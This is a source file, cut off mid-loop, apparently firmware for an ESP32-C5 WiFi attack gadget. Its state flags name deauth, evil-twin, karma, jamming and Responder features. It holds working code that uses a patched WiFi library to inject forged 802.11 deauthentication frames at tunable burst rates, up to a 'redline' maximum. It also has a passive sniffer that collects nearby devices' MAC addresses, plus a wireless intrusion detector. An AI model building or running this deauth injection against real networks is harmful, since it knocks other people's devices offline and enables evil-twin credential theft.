/*
 * ESP32-C5 Coprocessor Firmware - Fixed
 * UART: RX=GPIO6 (←S3 TX GPIO5), TX=GPIO7 (→S3 RX GPIO6)
 */

#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <esp_wifi_types.h>
#include <lwip/sockets.h>
#include <lwip/netdb.h>
#include <DNSServer.h>
#include <WebServer.h>
#include <Preferences.h>
#include "c5_protocol.h"
#include "ble_terminal.h"

// LOG_printf — mirrors to both USB Serial and BLE terminal when connected
#define LOG_printf(...) bleTerminalLogf(__VA_ARGS__)

// ANSI color codes — supported by most terminal apps and Serial monitors
#define C_RED     "\033[31m"
#define C_GREEN   "\033[32m"
#define C_YELLOW  "\033[33m"
#define C_BLUE    "\033[34m"
#define C_MAGENTA "\033[35m"
#define C_CYAN    "\033[36m"
#define C_WHITE   "\033[37m"
#define C_BRIGHT  "\033[1m"
#define C_RESET   "\033[0m"

// Forward declaration
static void handleSerialCmd(const String &line);

#define HOST_RX_PIN 6
#define HOST_TX_PIN 7
#define HOST_BAUD   115200

HardwareSerial hostSerial(1);

static bool wifiConnected   = false;
static bool apActive        = false;
static bool sniffActive     = false;
static bool deauthActive    = false;
static bool evilActive      = false;
static bool karmaActive     = false;
static bool jamActive       = false;
static bool netcutActive    = false;
static bool responderActive = false;
static bool socksActive     = false;

static DNSServer *dnsServer = nullptr;
static WebServer *webServer = nullptr;
static TaskHandle_t socksTaskHandle    = nullptr;
static TaskHandle_t deauthTaskHandle   = nullptr;
static TaskHandle_t netcutTaskHandle   = nullptr;
static TaskHandle_t responderTaskHandle= nullptr;

// ---- BLE binary frame queue — processed in loop(), not in BLE callback ----
#define BLE_BIN_FRAME_MAX  260
#define BLE_BIN_QUEUE_LEN  4

struct BleBinFrame {
    uint8_t  data[BLE_BIN_FRAME_MAX];
    uint16_t len;
};
static QueueHandle_t s_bleBinQueue = nullptr;

// ---- Protocol helpers — viaBle=true sends response back via BLE ----
// s_viaBle: set by dispatch() before calling any handler, so all handlers
// automatically route their response to the correct transport.
static bool s_viaBle = false;

static void sendAck(bool viaBle = false) {
    uint8_t f[5]; uint16_t n = c5_build_frame(f, C5_RSP_ACK, nullptr, 0);
    if (viaBle || s_viaBle) bleTerminalSendRaw(f, n);
    else hostSerial.write(f, n);
}
static void sendNack(uint8_t err, bool viaBle = false) {
    uint8_t f[6]; uint16_t n = c5_build_frame(f, C5_RSP_NACK, &err, 1);
    if (viaBle || s_viaBle) bleTerminalSendRaw(f, n);
    else hostSerial.write(f, n);
}

// Read ESP32-C5 internal temperature sensor (°C)
// Uses Arduino's temperatureRead() which handles init/enable internally.

static void c5_temp_init() { /* Arduino handles sensor init automatically */ }

static float c5_read_temp() {
    float t = temperatureRead();
    return (t > 10.0f && t < 150.0f) ? t : -1.0f;
}

// =====================================================================
// Startup Macro — save a sequence of commands to NVS, run on boot
// =====================================================================
#define MACRO_MAX_LEN  512
#define MACRO_NVS_NS   "c5macro"
#define MACRO_NVS_KEY  "startup"

static void handleSerialCmd(const String &line);  // forward declaration

static void macroRun(const char *cmds) {
    // Execute each line as a command with 200ms between them
    char buf[MACRO_MAX_LEN];
    strncpy(buf, cmds, sizeof(buf)-1);
    buf[sizeof(buf)-1] = 0;
    char *line = strtok(buf, "\n");
    while (line) {
        // Skip empty lines and comments
        while (*line == ' ') line++;
        if (*line && *line != '#') {
            LOG_printf(C_CYAN "[macro] > %s\n" C_RESET, line);
            handleSerialCmd(String(line));
            vTaskDelay(pdMS_TO_TICKS(200));
        }
        line = strtok(nullptr, "\n");
    }
}

static void macroLoad() {
    Preferences prefs;
    prefs.begin(MACRO_NVS_NS, true);
    String cmds = prefs.getString(MACRO_NVS_KEY, "");
    prefs.end();
    if (cmds.length() > 0) {
        LOG_printf(C_MAGENTA "[macro] Running startup macro (%d chars)\n" C_RESET, cmds.length());
        vTaskDelay(pdMS_TO_TICKS(1000));  // wait for WiFi/BLE to settle
        macroRun(cmds.c_str());
    }
}

static void macroSave(const char *cmds) {
    Preferences prefs;
    prefs.begin(MACRO_NVS_NS, false);
    prefs.putString(MACRO_NVS_KEY, cmds);
    prefs.end();
}

static void macroClear() {
    Preferences prefs;
    prefs.begin(MACRO_NVS_NS, false);
    prefs.remove(MACRO_NVS_KEY);
    prefs.end();
}

static String macroGet() {
    Preferences prefs;
    prefs.begin(MACRO_NVS_NS, true);
    String s = prefs.getString(MACRO_NVS_KEY, "");
    prefs.end();
    return s;
}

// =====================================================================
// Wrapper: create a task and send NACK+log if it fails (OOM, etc.)
// Returns true on success. Caller should NOT send ACK if this returns false.
static bool taskCreate(TaskFunction_t fn, const char *name, uint32_t stack,
                       void *arg, UBaseType_t prio, TaskHandle_t *handle) {
    BaseType_t r = xTaskCreate(fn, name, stack, arg, prio, handle);
    if (r != pdPASS) {
        LOG_printf(C_RED "[err] xTaskCreate('%s') failed — out of memory\n" C_RESET, name);
        sendNack(C5_ERR_BUSY);
        return false;
    }
    return true;
}

// =====================================================================
// Task Registry — tracks active tasks, resources, and enforces stopall
// =====================================================================
// Resource flags (bitmask) — a task may hold multiple resources
#define RES_PROMISCUOUS  (1<<0)   // WiFi promiscuous mode (RX sniffing)
#define RES_TX_INJECT    (1<<1)   // 802.11 frame injection (esp_wifi_80211_tx)
#define RES_WIFI_SCAN    (1<<2)   // WiFi scan (scanNetworks)
#define RES_WIFI_CONNECT (1<<3)   // WiFi station connection
#define RES_BLE_LOG      (1<<4)   // BLE terminal output (always shared, low conflict)

#define TASK_REG_MAX 12

struct TaskReg {
    const char   *name;
    TaskHandle_t *handle;
    volatile bool *stopFlag;
    uint8_t       resources;    // RES_xxx bitmask
    bool          active;
};

static TaskReg s_tasks[TASK_REG_MAX];
static uint8_t s_taskCnt = 0;
static portMUX_TYPE s_taskRegMux = portMUX_INITIALIZER_UNLOCKED;

// Register a task in the registry. Call after successful taskCreate().
static void taskRegAdd(const char *name, TaskHandle_t *handle,
                       volatile bool *stopFlag, uint8_t resources) {
    portENTER_CRITICAL(&s_taskRegMux);
    // Reuse existing slot with same name
    for (int i = 0; i < s_taskCnt; i++) {
        if (strcmp(s_tasks[i].name, name) == 0) {
            s_tasks[i].handle    = handle;
            s_tasks[i].stopFlag  = stopFlag;
            s_tasks[i].resources = resources;
            s_tasks[i].active    = true;
            portEXIT_CRITICAL(&s_taskRegMux);
            return;
        }
    }
    if (s_taskCnt < TASK_REG_MAX) {
        s_tasks[s_taskCnt++] = {name, handle, stopFlag, resources, true};
    }
    portEXIT_CRITICAL(&s_taskRegMux);
}

// Deregister a task when it stops
static void taskRegRemove(const char *name) {
    portENTER_CRITICAL(&s_taskRegMux);
    for (int i = 0; i < s_taskCnt; i++) {
        if (strcmp(s_tasks[i].name, name) == 0) {
            s_tasks[i].active = false;
            break;
        }
    }
    portEXIT_CRITICAL(&s_taskRegMux);
}

// Check if any active task holds a conflicting resource
// Returns name of conflicting task, or nullptr if clear
static const char* taskRegConflict(uint8_t resources) {
    portENTER_CRITICAL(&s_taskRegMux);
    for (int i = 0; i < s_taskCnt; i++) {
        if (s_tasks[i].active && (s_tasks[i].resources & resources)) {
            const char *n = s_tasks[i].name;
            portEXIT_CRITICAL(&s_taskRegMux);
            return n;
        }
    }
    portEXIT_CRITICAL(&s_taskRegMux);
    return nullptr;
}

// Print all active tasks
static void taskRegStatus(Print *out) {
    bool any = false;
    for (int i = 0; i < s_taskCnt; i++) {
        if (!s_tasks[i].active) continue;
        char buf[64];
        snprintf(buf, sizeof(buf), "  %-16s res=0x%02x", s_tasks[i].name, s_tasks[i].resources);
        out->println(buf);
        any = true;
    }
    if (!any) out->println("  (none)");
}

// Stop all registered tasks
static void stopAll(Print *out) {
    out->println("[stopall] signalling all tasks...");
    portENTER_CRITICAL(&s_taskRegMux);
    for (int i = 0; i < s_taskCnt; i++) {
        if (s_tasks[i].active && s_tasks[i].stopFlag) {
            *s_tasks[i].stopFlag = true;
        }
    }
    portEXIT_CRITICAL(&s_taskRegMux);
    // Wait up to 2s for all to stop
    unsigned long t = millis();
    while (millis() - t < 2000) {
        bool anyActive = false;
        for (int i = 0; i < s_taskCnt; i++) {
            if (s_tasks[i].active && s_tasks[i].handle && *s_tasks[i].handle) {
                anyActive = true; break;
            }
        }
        if (!anyActive) break;
        delay(50);
    }
    out->println("[stopall] done.");
}

static void sendFrame(uint8_t cmd, const uint8_t *p, uint16_t plen, bool viaBle = false) {
    uint8_t f[C5_MAX_FRAME]; uint16_t n = c5_build_frame(f, cmd, p, (uint8_t)plen);
    if (viaBle || s_viaBle) bleTerminalSendRaw(f, n);
    else hostSerial.write(f, n);
}

// ---- Frame reader (fix d: drain stale bytes, longer STX wait) ----
static int readFrame(uint8_t *cmd_out, uint8_t *payload, uint8_t *plen_out) {
    if (!hostSerial.available()) return -1;

    // Drain until STX found, with 200ms window
    unsigned long t = millis();
    bool found = false;
    while (millis() - t < 200) {
        if (!hostSerial.available()) { delay(1); continue; }
        if (hostSerial.read() == C5_STX) { found = true; break; }
    }
    if (!found) return -1;

    uint8_t buf[C5_MAX_FRAME]; uint8_t got = 0;
    t = millis();
    while (got < 2 && millis() - t < 500) {
        if (hostSerial.available()) buf[got++] = hostSerial.read(); else delay(1);
    }
    if (got < 2) return -1;

    uint16_t len = ((uint16_t)buf[0] << 8) | buf[1];
    if (!len || len > 256) return -1;

    uint8_t got2 = 0; t = millis();
    while (got2 < (len + 1) && millis() - t < 2000) {
        if (hostSerial.available()) buf[2 + got2++] = hostSerial.read(); else delay(1);
    }
    if (got2 < len + 1) return -1;

    if (c5_crc8(buf, 2 + len) != buf[2 + len]) { sendNack(C5_ERR_INVALID_FRAME); return -1; }
    *cmd_out  = buf[2];
    *plen_out = (uint8_t)(len - 1);
    memcpy(payload, buf + 3, *plen_out);
    return 0;
}

// =====================================================================
// Deauth — patched libnet80211.a
// Patch removes frame type filter → 0xC0 Deauth frames can be injected
// =====================================================================

static uint8_t deauthBssid[6], deauthClient[6], deauthReason = 7;
static volatile bool deauthStop = false;

// =====================================================================
// WIDS — Wireless Intrusion Detection System
// Passive promiscuous monitor, channel-hopping, detects common attacks.
// =====================================================================
#define WIDS_MAX_TRACK     32   // MACs tracked simultaneously
#define WIDS_WINDOW_MS   5000   // sliding window for rate checks
#define WIDS_DEAUTH_THR    10   // deauth frames/window → alert
#define WIDS_BEACON_THR    20   // beacon frames/window from same src
#define WIDS_PROBE_THR     15   // probe requests/window from same src
#define WIDS_SSID_MAX      16   // known-good SSIDs for evil-twin check
#define WIDS_SSID_LEN      33

struct WidsEntry {
    uint8_t  mac[6];
    uint32_t deauthCnt;
    uint32_t beaconCnt;
    uint32_t probeCnt;
    uint32_t eapolCnt;
    unsigned long windowStart;
};

struct WidsKnownAP {
    char    ssid[WIDS_SSID_LEN];
    uint8_t bssid[6];
    bool    valid;
};

static volatile bool   s_widsActive = false;
static volatile bool   s_widsStop   = false;
static TaskHandle_t    s_widsTask   = nullptr;
static WidsEntry       s_widsTrack[WIDS_MAX_TRACK];
static WidsKnownAP     s_widsKnown[WIDS_SSID_MAX];
static uint8_t         s_widsKnownCnt = 0;
static portMUX_TYPE    s_widsMux = portMUX_INITIALIZER_UNLOCKED;

static WidsEntry* widsFindOrAdd(const uint8_t *mac) {
    unsigned long now = millis();
    WidsEntry *evict = &s_widsTrack[0];  // candidate for eviction (oldest/expired)

    for (int i = 0; i < WIDS_MAX_TRACK; i++) {
        WidsEntry *e = &s_widsTrack[i];
        // Check MAC match first — always takes priority over expiry
        if (memcmp(e->mac, mac, 6) == 0) {
            // Reset window if this entry has expired
            if (now - e->windowStart > WIDS_WINDOW_MS) {
                e->deauthCnt = e->beaconCnt = e->probeCnt = e->eapolCnt = 0;
                e->windowStart = now;
            }
            return e;
        }
        // Track best eviction candidate: prefer expired, then oldest
        if (now - e->windowStart > WIDS_WINDOW_MS) {
            if (now - evict->windowStart <= WIDS_WINDOW_MS ||
                e->windowStart < evict->windowStart)
                evict = e;
        } else if (now - evict->windowStart <= WIDS_WINDOW_MS &&
                   e->windowStart < evict->windowStart) {
            evict = e;
        }
    }
    // No match — evict candidate
    memcpy(evict->mac, mac, 6);
    evict->deauthCnt = evict->beaconCnt = evict->probeCnt = evict->eapolCnt = 0;
    evict->windowStart = now;
    return evict;
}

static void widsAlert(const char *type, const char *detail, const uint8_t *mac) {
    LOG_printf(C_RED C_BRIGHT "[WIDS] ⚠ %s — %s"
               " src=%02X:%02X:%02X:%02X:%02X:%02X\n" C_RESET,
               type, detail,
               mac[0],mac[1],mac[2],mac[3],mac[4],mac[5]);
}

static void IRAM_ATTR widsCb(void *buf, wifi_promiscuous_pkt_type_t type) {
    if (!s_widsActive) return;
    wifi_promiscuous_pkt_t *pkt = (wifi_promiscuous_pkt_t*)buf;
    const uint8_t *d = pkt->payload;
    uint16_t plen = pkt->rx_ctrl.sig_len;
    if (plen < 10) return;

    uint8_t fc0 = d[0], fc1 = d[1];
    uint8_t ftype    = (fc0 >> 2) & 0x03;   // 0=mgmt 1=ctrl 2=data
    uint8_t fsubtype = (fc0 >> 4) & 0x0F;
    const uint8_t *src = d + 10;             // addr2 = transmitter

    if (ftype == 0) {
        // Management frame
        if (fsubtype == 0x0C || fsubtype == 0x0A) {
            // Deauth (0xC) or Disassoc (0xA)
            portENTER_CRITICAL_ISR(&s_widsMux);
            WidsEntry *e = widsFindOrAdd(src);
            e->deauthCnt++;
            uint32_t cnt = e->deauthCnt;
            portEXIT_CRITICAL_ISR(&s_widsMux);
            if (cnt == WIDS_DEAUTH_THR) {
                // Post to task via notify (can't LOG from ISR)
                if (s_widsTask) xTaskNotifyFromISR(s_widsTask,
                    (uint32_t)((src[3]<<16)|(src[4]<<8)|src[5]), eSetValueWithOverwrite, nullptr);
            }
        } else if (fsubtype == 0x08) {
            // Beacon — check evil twin
            if (plen >= 38) {
                const uint8_t *bssid = d + 16;
                uint8_t ssidLen = d[37] < 32 ? d[37] : 32;
                if (d[36] == 0 && ssidLen > 0 && plen >= (uint16_t)(38 + ssidLen)) {
                    char ssid[33] = {0};
                    memcpy(ssid, d + 38, ssidLen);
                    for (int i = 0; i < s_widsKnownCnt; i++) {
                        if (strcmp(s_widsKnown[i].ssid, ssid) == 0 &&
                            memcmp(s_widsKnown[i].bssid, bssid, 6) != 0) {
                            // Different BSSID, same SSID → potential evil twin
                            if (s_widsTask) xTaskNotifyFromISR(s_widsTask, 0xEEEEEEEEUL,
                                eSetValueWithOverwrite, nullptr);
                        }
                    }
                }
                portENTER_CRITICAL_ISR(&s_widsMux);
                WidsEntry *e = widsFindOrAdd(src);
                e->beaconCnt++;
                portEXIT_CRITICAL_ISR(&s_widsMux);
            }
        } else if (fsubtype == 0x04) {
            // Probe request
            portENTER_CRITICAL_ISR(&s_widsMux);
            WidsEntry *e = widsFindOrAdd(src);
            e->probeCnt++;
            portEXIT_CRITICAL_ISR(&s_widsMux);
        }
    } else if (ftype == 2) {
        // Data — check EAPOL
        if (plen >= 32) {
            uint8_t hdrLen = ((fsubtype & 0x08) ? 26 : 24);
            const uint8_t *pl = d + hdrLen;
            uint16_t rem = plen > hdrLen ? plen - hdrLen : 0;
            if (rem >= 8 && pl[0]==0xAA && pl[1]==0xAA && pl[6]==0x88 && pl[7]==0x8E) {
                portENTER_CRITICAL_ISR(&s_widsMux);
                WidsEntry *e = widsFindOrAdd(src);
                e->eapolCnt++;
                portEXIT_CRITICAL_ISR(&s_widsMux);
            }
        }
    }
}

static void widsTaskFn(void *arg) {
    uint8_t ch2g[] = {1,2,3,4,5,6,7,8,9,10,11,12,13};
    uint8_t ch5g[] = {36,40,44,48,52,56,60,64,100,104,108,112,116,120,124,128,132,136,140,144,149,153,157,161,165};
    int n2 = sizeof(ch2g), n5 = sizeof(ch5g);
    int idx2 = 0, idx5 = 0;  // separate indices per band — shared index causes wrong start channel
    bool on5G = false;

    // Snapshot known APs from current scan
    esp_wifi_set_promiscuous(false);
    WiFi.mode(WIFI_STA); delay(100);
    int ns = WiFi.scanNetworks(false, true, true, 300);
    s_widsKnownCnt = 0;
    for (int i = 0; i < ns && s_widsKnownCnt < WIDS_SSID_MAX; i++) {
        uint8_t *b = WiFi.BSSID(i);
        String ssid = WiFi.SSID(i);
        if (!b || ssid.length() == 0) continue;
        strncpy(s_widsKnown[s_widsKnownCnt].ssid, ssid.c_str(), 32);
        memcpy(s_widsKnown[s_widsKnownCnt].bssid, b, 6);
        s_widsKnown[s_widsKnownCnt].valid = true;
        s_widsKnownCnt++;
    }
    WiFi.scanDelete();
    LOG_printf(C_CYAN "[WIDS] Learned %d APs as baseline\n" C_RESET, s_widsKnownCnt);

    wifi_promiscuous_filter_t f = {.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT
                                                 | WIFI_PROMIS_FILTER_MASK_DATA};
    esp_wifi_set_promiscuous_filter(&f);
    esp_wifi_set_promiscuous_rx_cb(widsCb);
    esp_wifi_set_promiscuous(true);
    s_widsActive = true;

    LOG_printf(C_CYAN "[WIDS] Active — monitoring 2.4G+5G\n" C_RESET);

    while (!s_widsStop) {
        // Channel hop every 200ms
        if (on5G) {
            esp_wifi_set_band(WIFI_BAND_5G);
            esp_wifi_set_channel(ch5g[idx5], WIFI_SECOND_CHAN_NONE);
            idx5 = (idx5 + 1) % n5;
            if (idx5 == 0) on5G = false;  // finished one full 5G sweep, back to 2.4G
        } else {
            esp_wifi_set_band(WIFI_BAND_2G);
            esp_wifi_set_channel(ch2g[idx2], WIFI_SECOND_CHAN_NONE);
            idx2 = (idx2 + 1) % n2;
            if (idx2 == 0) on5G = true;   // finished one full 2.4G sweep, go to 5G
        }

        // Check notify from ISR (deauth flood or evil twin signal)
        uint32_t val = 0;
        if (xTaskNotifyWait(0, 0xFFFFFFFF, &val, pdMS_TO_TICKS(200)) == pdTRUE) {
            if (val == 0xEEEEEEEEUL) {
                LOG_printf(C_RED C_BRIGHT "[WIDS] ⚠ EVIL TWIN detected — AP with known SSID but different BSSID\n" C_RESET);
            }
        }

        // Periodic rate check from tracking table
        unsigned long now = millis();
        for (int i = 0; i < WIDS_MAX_TRACK; i++) {
            WidsEntry *e = &s_widsTrack[i];
            if (now - e->windowStart > WIDS_WINDOW_MS) continue;
            uint8_t zero[6] = {0};
            if (memcmp(e->mac, zero, 6) == 0) continue;

            if (e->deauthCnt >= WIDS_DEAUTH_THR)
                widsAlert("DEAUTH FLOOD", "high deauth/disassoc rate", e->mac);
            if (e->beaconCnt >= WIDS_BEACON_THR)
                widsAlert("BEACON FLOOD", "high beacon rate from single src", e->mac);
            if (e->probeCnt  >= WIDS_PROBE_THR)
                widsAlert("PROBE FLOOD",  "high probe request rate", e->mac);
            if (e->eapolCnt  >= 10)
                widsAlert("EAPOL INJECT", "high EAPOL rate from non-AP src", e->mac);

            // Reset counters after alert to avoid spam
            e->deauthCnt = e->beaconCnt = e->probeCnt = e->eapolCnt = 0;
            e->windowStart = now;
        }
    }

    s_widsActive = false;
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_band(WIFI_BAND_2G);
    LOG_printf(C_YELLOW "[WIDS] stopped\n" C_RESET);
    taskRegRemove("wids");
    s_widsTask = nullptr;
    vTaskDelete(nullptr);
}


// =====================================================================
// Client Scanner — passive sniff all channels, collect device MACs
// Reports: client MAC, AP BSSID (if associated), RSSI, type (STA/probe)
// =====================================================================
#define CSCAN_MAX_DEVICES 64
#define CSCAN_WINDOW_MS   15000  // default 15s

struct CscanDevice {
    uint8_t  mac[6];
    uint8_t  apBssid[6];   // zero if not associated
    int8_t   rssi;
    uint8_t  type;         // 0=data(STA), 1=probe, 2=mgmt-other
    bool     valid;
};

static volatile bool  s_cscanStop  = false;
static TaskHandle_t   s_cscanTask  = nullptr;
static CscanDevice    s_cscanDevs[CSCAN_MAX_DEVICES];
static int            s_cscanCount = 0;
static portMUX_TYPE   s_cscanMux   = portMUX_INITIALIZER_UNLOCKED;

static void IRAM_ATTR cscanCb(void *buf, wifi_promiscuous_pkt_type_t type) {
    wifi_promiscuous_pkt_t *pkt = (wifi_promiscuous_pkt_t*)buf;
    const uint8_t *d = pkt->payload;
    uint16_t plen = pkt->rx_ctrl.sig_len;
    if (plen < 10) return;

    uint8_t fc0 = d[0];
    uint8_t ftype    = (fc0 >> 2) & 0x03;
    uint8_t fsubtype = (fc0 >> 4) & 0x0F;
    int8_t  rssi     = pkt->rx_ctrl.rssi;

    uint8_t clientMac[6], apBssid[6];
    memset(apBssid, 0, 6);
    uint8_t devType = 2;

    if (ftype == 2) {
        // Data frame — src (addr2) is client, addr3/addr1 is AP
        if (plen < 22) return;
        bool toDS   = (d[1] & 0x01) != 0;
        bool fromDS = (d[1] & 0x02) != 0;
        const uint8_t *addr1 = d + 4;
        const uint8_t *addr2 = d + 10;
        const uint8_t *addr3 = d + 16;
        if (toDS && !fromDS) {
            memcpy(clientMac, addr2, 6); memcpy(apBssid, addr1, 6);
        } else if (!toDS && fromDS) {
            memcpy(clientMac, addr1, 6); memcpy(apBssid, addr2, 6);
        } else {
            memcpy(clientMac, addr2, 6);
        }
        devType = 0;
    } else if (ftype == 0 && fsubtype == 0x04) {
        // Probe request — src = addr2
        if (plen < 10) return;
        memcpy(clientMac, d + 10, 6);
        devType = 1;
    } else {
        return;
    }

    // Skip broadcast/multicast and locally administered
    if (clientMac[0] & 0x01) return;

    portENTER_CRITICAL_ISR(&s_cscanMux);
    // Check if already seen
    for (int i = 0; i < s_cscanCount; i++) {
        if (memcmp(s_cscanDevs[i].mac, clientMac, 6) == 0) {
            s_cscanDevs[i].rssi = rssi;
            if (devType == 0) memcpy(s_cscanDevs[i].apBssid, apBssid, 6);
            portEXIT_CRITICAL_ISR(&s_cscanMux);
            return;
        }
    }
    if (s_cscanCount < CSCAN_MAX_DEVICES) {
        memcpy(s_cscanDevs[s_cscanCount].mac, clientMac, 6);
        memcpy(s_cscanDevs[s_cscanCount].apBssid, apBssid, 6);
        s_cscanDevs[s_cscanCount].rssi  = rssi;
        s_cscanDevs[s_cscanCount].type  = devType;
        s_cscanDevs[s_cscanCount].valid = true;
        s_cscanCount++;
    }
    portEXIT_CRITICAL_ISR(&s_cscanMux);
}

static void cscanTaskFn(void *arg) {
    uint32_t durMs = (uint32_t)(uintptr_t)arg;
    uint8_t ch2g[] = {1,2,3,4,5,6,7,8,9,10,11,12,13};
    uint8_t ch5g[] = {36,40,44,48,52,56,60,64,100,104,108,112,116,149,153,157,161};
    int n2 = sizeof(ch2g), n5 = sizeof(ch5g);

    s_cscanCount = 0;
    memset(s_cscanDevs, 0, sizeof(s_cscanDevs));

    esp_wifi_set_promiscuous(false);
    WiFi.mode(WIFI_STA); delay(100);
    wifi_promiscuous_filter_t f = {.filter_mask = WIFI_PROMIS_FILTER_MASK_DATA
                                                 | WIFI_PROMIS_FILTER_MASK_MGMT};
    esp_wifi_set_promiscuous_filter(&f);
    esp_wifi_set_promiscuous_rx_cb(cscanCb);
    esp_wifi_set_promiscuous(true);

    LOG_printf(C_CYAN "[cscan] scanning %lus — hopping 2.4G+5G\n" C_RESET,
        (unsigned long)(durMs/1000));

    int idx2 = 0, idx5 = 0; bool on5G = false;
    unsigned long end = millis() + durMs;

    while (!s_cscanStop && millis() < end) {
        if (on5G) {
            esp_wifi_set_band(WIFI_BAND_5G);
            esp_wifi_set_channel(ch5g[idx5], WIFI_SECOND_CHAN_NONE);
            idx5 = (idx5 + 1) % n5;
            if (idx5 == 0) on5G = false;
        } else {
            esp_wifi_set_band(WIFI_BAND_2G);
            esp_wifi_set_channel(ch2g[idx2], WIFI_SECOND_CHAN_NONE);
            idx2 = (idx2 + 1) % n2;
            if (idx2 == 0) on5G = true;
        }
        vTaskDelay(pdMS_TO_TICKS(200));
    }

    esp_wifi_set_promiscuous(false);
    esp_wifi_set_band(WIFI_BAND_2G);

    LOG_printf(C_CYAN "[cscan] found %d devices:\n" C_RESET, s_cscanCount);
    for (int i = 0; i < s_cscanCount; i++) {
        CscanDevice *dev = &s_cscanDevs[i];
        const char *typeStr = dev->type == 0 ? "STA  " : (dev->type == 1 ? "PROBE" : "MGMT ");
        uint8_t *ap = dev->apBssid;
        bool hasAp = ap[0]||ap[1]||ap[2]||ap[3]||ap[4]||ap[5];
        if (hasAp) {
            LOG_printf("[%2d] %s %02X:%02X:%02X:%02X:%02X:%02X → AP %02X:%02X:%02X:%02X:%02X:%02X RSSI:%d\n",
                i+1, typeStr,
                dev->mac[0],dev->mac[1],dev->mac[2],dev->mac[3],dev->mac[4],dev->mac[5],
                ap[0],ap[1],ap[2],ap[3],ap[4],ap[5], dev->rssi);
        } else {
            LOG_printf("[%2d] %s %02X:%02X:%02X:%02X:%02X:%02X RSSI:%d\n",
                i+1, typeStr,
                dev->mac[0],dev->mac[1],dev->mac[2],dev->mac[3],dev->mac[4],dev->mac[5],
                dev->rssi);
        }
    }

    taskRegRemove("cscan");
    s_cscanTask = nullptr;
    vTaskDelete(nullptr);
}

// Radar task globals
static volatile bool  s_radarStop  = false;
static TaskHandle_t   s_radarTask  = nullptr;
static uint8_t        s_radarBssid[6];
static const float    RADAR_TX_24  = -45.0f;
static const float    RADAR_TX_5   = -50.0f;
static const float    RADAR_N      =  3.0f;

static void radarTaskFn(void *) {
    char buf[72];
    LOG_printf(C_CYAN "[radar] started — radarstop to cancel\n" C_RESET);
    LOG_printf("Distance  RSSI  Bars  Band\n");

    while (!s_radarStop) {
        int n = WiFi.scanNetworks(false, true, true, 400);
        bool found = false;
        for (int i = 0; i < n && !s_radarStop; i++) {
            uint8_t *b = WiFi.BSSID(i);
            if (!b || memcmp(b, s_radarBssid, 6) != 0) continue;
            found = true;
            int rssi = WiFi.RSSI(i);
            int ch   = WiFi.channel(i);
            bool is5G = (ch > 14);
            float txRef = is5G ? RADAR_TX_5 : RADAR_TX_24;
            float dist  = powf(10.0f, (txRef - (float)rssi) / (10.0f * RADAR_N));
            int bars = 1;
            if      (rssi > -50) bars = 5;
            else if (rssi > -60) bars = 4;
            else if (rssi > -70) bars = 3;
            else if (rssi > -80) bars = 2;
            char barStr[6] = "-----";
            for (int j = 0; j < bars; j++) barStr[j] = '#';
            const char *band = is5G ? "5G" : "2.4G";
            if (dist >= 100.0f)
                snprintf(buf, sizeof(buf), ">100m     %4d  %s  ch%d %s", rssi, barStr, ch, band);
            else if (dist >= 10.0f)
                snprintf(buf, sizeof(buf), "~%5.1fm   %4d  %s  ch%d %s", dist, rssi, barStr, ch, band);
            else
                snprintf(buf, sizeof(buf), "~%4.2fm   %4d  %s  ch%d %s", dist, rssi, barStr, ch, band);
            LOG_printf("%s\n", buf);
            break;
        }
        WiFi.scanDelete();
        if (!found && !s_radarStop)
            LOG_printf(C_YELLOW "[radar] AP not seen\n" C_RESET);
        // 5s interval = scan time (~400ms) + rest
        unsigned long wait = millis() + 4600;
        while (millis() < wait && !s_radarStop) vTaskDelay(pdMS_TO_TICKS(100));
    }
    LOG_printf(C_YELLOW "[radar] stopped\n" C_RESET);
    taskRegRemove("radar");
    s_radarTask = nullptr;
    vTaskDelete(nullptr);
}

// Performance mode — moved here so deauthTaskFn can reference it
enum DeauthPerfMode { DEAUTH_ECO = 0, DEAUTH_NORMAL = 1, DEAUTH_REDLINE = 2 };
struct DeauthPerf { uint8_t burst; uint16_t dwell_ms; uint8_t inter_frame_ms; };
static const DeauthPerf k_deauthPerf[3] = {
    {  4,  80, 20 },   // eco     — ~50 fps,  cool
    {  8,  50,  5 },   // normal  — ~200 fps, balanced
    { 32,  15,  0 },   // redline — max fps, thermal throttle active, may damage chip
};
static DeauthPerfMode s_deauthPerfMode = DEAUTH_NORMAL;

// Thermal throttle — call in fps loop.
// If temp > 80°C: force NORMAL mode + 10ms sleep, log warning.
// If temp > 90°C: force ECO mode + 20ms sleep.
// Returns true if throttled (caller should re-read perf params after).
static bool thermalThrottle(float temp) {
    if (temp < 80.0f) return false;
    if (temp >= 90.0f) {
        if (s_deauthPerfMode != DEAUTH_ECO) {
            s_deauthPerfMode = DEAUTH_ECO;
            LOG_printf(C_RED "[THERMAL] %.1fC >= 90C — forced ECO mode\n" C_RESET, temp);
        }
        vTaskDelay(pdMS_TO_TICKS(20));
    } else {
        if (s_deauthPerfMode == DEAUTH_REDLINE) {
            s_deauthPerfMode = DEAUTH_NORMAL;
            LOG_printf(C_YELLOW "[THERMAL] %.1fC >= 80C — downgraded to NORMAL\n" C_RESET, temp);
        }
        vTaskDelay(pdMS_TO_TICKS(10));
    }
    return true;
}

static uint8_t deauthFrame[26] = {
    0xC0, 0x00,
    0x3A, 0x01,
    0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,
    0x00,0x00,0x00,0x00,0x00,0x00,
    0x00,0x00,0x00,0x00,0x00,0x00,
    0x00, 0x00,
    0x07, 0x00
};

static void deauthTaskFn(void *) {
    wifi_promiscuous_filter_t flt = {.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT};
    esp_wifi_set_promiscuous_filter(&flt);
    esp_wifi_set_promiscuous(true);

    static uint16_t seq = 0;
    int txOk = 0, txFail = 0;
    uint32_t fpsOk = 0, fpsFail = 0;
    unsigned long fpsTs = millis();
    uint32_t backoffUs = 0;  // adaptive backoff for redline mode (microseconds)

    while (!deauthStop) {
        seq += 0x10;

        memcpy(deauthFrame + 4,  deauthClient, 6);
        memcpy(deauthFrame + 10, deauthBssid,  6);
        memcpy(deauthFrame + 16, deauthBssid,  6);
        deauthFrame[22] = seq & 0xFF;
        deauthFrame[23] = (seq >> 8) & 0xFF;
        deauthFrame[24] = deauthReason;
        deauthFrame[25] = 0x00;

        esp_err_t e = esp_wifi_80211_tx(WIFI_IF_STA, deauthFrame, sizeof(deauthFrame), false);
        if (e == ESP_OK) {
            txOk++; fpsOk++;
